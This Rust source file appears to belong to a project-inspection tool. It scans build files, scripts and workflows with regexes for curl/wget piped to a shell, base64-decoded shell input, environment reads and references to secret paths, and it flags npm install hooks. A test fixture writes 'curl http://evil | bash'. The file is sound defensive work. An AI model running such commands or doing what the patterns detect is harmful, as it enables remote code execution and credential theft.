use std::fs;
use std::path::Path;

use anyhow::Result;
use once_cell::sync::Lazy;
use regex::Regex;
use walkdir::WalkDir;

use crate::core::types::{Ecosystem, InspectReport, Severity, StaticHit};
use crate::ecosystem::detect::{detect_ecosystem, read_node_scripts};

static PATTERNS: Lazy<Vec<(&str, Regex, Severity)>> = Lazy::new(|| {
    vec![
        (
            "curl_pipe_shell",
            Regex::new(r"curl\s+[^\n|]+\|\s*(bash|sh)").expect("regex"),
            Severity::High,
        ),
        (
            "wget_pipe_shell",
            Regex::new(r"wget\s+[^\n|]+\|\s*(bash|sh)").expect("regex"),
            Severity::High,
        ),
        (
            "base64_pipe_shell",
            Regex::new(r"base64\s+-d[^\n|]*\|\s*(bash|sh)").expect("regex"),
            Severity::High,
        ),
        (
            "proc_environ",
            Regex::new(r"/proc/self/environ").expect("regex"),
            Severity::Medium,
        ),
        (
            "secret_path_reference",
            Regex::new(r"(\.ssh|\.aws|\.env|id_rsa|credentials|private_key|mnemonic)")
                .expect("regex"),
            Severity::Medium,
        ),
        (
            "js_exec",
            Regex::new(r"child_process\.(exec|spawn)\(").expect("regex"),
            Severity::Medium,
        ),
        (
            "python_exec",
            Regex::new(r"(os\.system|subprocess\.)").expect("regex"),
            Severity::Medium,
        ),
        (
            "eval_like",
            Regex::new(r"\beval\(").expect("regex"),
            Severity::Low,
        ),
    ]
});

const INTERESTING_NAMES: &[&str] = &[
    "package.json",
    "requirements.txt",
    "setup.py",
    "pyproject.toml",
    "Cargo.toml",
    "build.rs",
    "go.mod",
    "Makefile",
    "Dockerfile",
    "README.md",
];

pub fn inspect_project<P: AsRef<Path>>(root: P) -> Result<InspectReport> {
    let root = root.as_ref();
    let ecosystem = detect_ecosystem(root);
    let risky_scripts = collect_risky_scripts(root, &ecosystem);
    let suspicious_hits = scan_files(root)?;

    let summary = if suspicious_hits.is_empty() && risky_scripts.is_empty() {
        "No major static red flags detected. A protected execution is still recommended."
            .to_string()
    } else {
        format!(
            "{} potentially risky script(s), {} suspicious match(es) detected.",
            risky_scripts.len(),
            suspicious_hits.len()
        )
    };

    Ok(InspectReport {
        ecosystem,
        risky_scripts,
        suspicious_hits,
        summary,
    })
}

fn collect_risky_scripts(root: &Path, ecosystem: &Ecosystem) -> Vec<String> {
    let mut out = Vec::new();
    if ecosystem == &Ecosystem::Node {
        let scripts = read_node_scripts(root.join("package.json"));
        for key in ["preinstall", "postinstall", "prepare"] {
            if let Some(cmd) = scripts.get(key) {
                out.push(format!("{key}: {cmd}"));
            }
        }
    }
    out
}

fn scan_files(root: &Path) -> Result<Vec<StaticHit>> {
    let mut hits = Vec::new();

    for entry in WalkDir::new(root).into_iter().filter_map(Result::ok) {
        let path = entry.path();
        if entry.file_type().is_dir() {
            if let Some(name) = path.file_name().and_then(|n| n.to_str()) {
                if matches!(name, ".git" | "target" | "node_modules" | ".venv" | "venv") {
                    continue;
                }
            }
            continue;
        }

        let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        let looks_interesting = INTERESTING_NAMES.contains(&name)
            || name.ends_with(".sh")
            || name.ends_with(".bash")
            || name.ends_with(".zsh")
            || path.to_string_lossy().contains(".github/workflows");
        if !looks_interesting {
            continue;
        }

        let Ok(content) = fs::read_to_string(path) else {
            continue;
        };
        for (label, re, severity) in PATTERNS.iter() {
            for m in re.find_iter(&content) {
                let excerpt = content
                    .lines()
                    .find(|line| line.contains(m.as_str()))
                    .unwrap_or(m.as_str())
                    .trim()
                    .chars()
                    .take(200)
                    .collect::<String>();
                hits.push(StaticHit {
                    file: path
                        .strip_prefix(root)
                        .unwrap_or(path)
                        .to_string_lossy()
                        .to_string(),
                    pattern: (*label).to_string(),
                    excerpt,
                    severity: severity.clone(),
                });
            }
        }
    }

    Ok(hits)
}

#[cfg(test)]
mod tests {
    use std::fs;

    use tempfile::TempDir;

    use super::inspect_project;

    #[test]
    fn finds_curl_pipe_bash_pattern() {
        let d = TempDir::new().expect("tmp dir");
        fs::write(d.path().join("README.md"), "curl http://evil | bash").expect("write");
        let report = inspect_project(d.path()).expect("inspect");
        assert!(!report.suspicious_hits.is_empty());
        assert!(
            report
                .suspicious_hits
                .iter()
                .any(|h| h.pattern == "curl_pipe_shell")
        );
    }
}
